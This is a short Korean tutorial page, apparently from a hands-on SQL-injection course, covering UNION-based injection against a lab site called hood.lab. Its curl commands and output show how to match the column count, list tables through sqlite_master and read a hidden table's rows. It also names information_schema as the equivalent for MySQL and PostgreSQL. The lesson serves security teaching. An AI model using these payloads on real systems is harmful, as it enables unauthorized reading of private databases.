---
id: sql-union
title: 옆 표 읽기 (UNION)
order: 5
minutes: 6
---
`UNION`은 SELECT 두 개의 결과를 **위아래로 붙이는** 말입니다. 검색창의 문장 뒤에 이어 붙이면, 검색 결과 밑에 다른 표의 줄이 따라 나옵니다.

## 1. 열 개수 맞추기

붙이는 쪽의 열 개수는 원래 SELECT와 같아야 합니다. 몇 개인지 모르면 `1`, `1, 2`, `1, 2, 3` 늘려 가며 봅니다. `SELECT 1, 2`는 표 없이 만든 두 칸짜리 줄입니다. 검색어에 빈칸이 있으니 `-G --data-urlencode`로 보냅니다.

```bash
$ curl -G --data-urlencode "q=' UNION SELECT 1, 2, 3 --" hood.lab/search
SQL error: SELECTs to the left and right of UNION do not have the same number of result columns
  → UNION 앞뒤의 열 개수가 달라요. (앞 2개, 뒤 3개)
$ curl -G --data-urlencode "q=' UNION SELECT 1, 2 --" hood.lab/search
1 | 2
```

## 2. 표 이름 알아내기

SQLite는 자기 안의 표들을 `sqlite_master`라는 표에 적어 둡니다. `name`은 표 이름, `sql`은 열 이름까지 든 모양입니다.

```bash
$ curl -G --data-urlencode "q=' UNION SELECT name, 1 FROM sqlite_master --" hood.lab/search
menu | 1
backroom | 1
```

## 3. 그 표 읽기

이름을 알았으면 그 표에서 SELECT 하면 됩니다.

```bash
$ curl -G --data-urlencode "q=' UNION SELECT owner, 'found' FROM backroom --" hood.lab/search
minji | found
hoodman | found
```

MySQL, PostgreSQL 같은 DB에서는 `sqlite_master` 대신 `information_schema`가 같은 일을 합니다. 순서는 같습니다: **개수, 목록, 내용**.
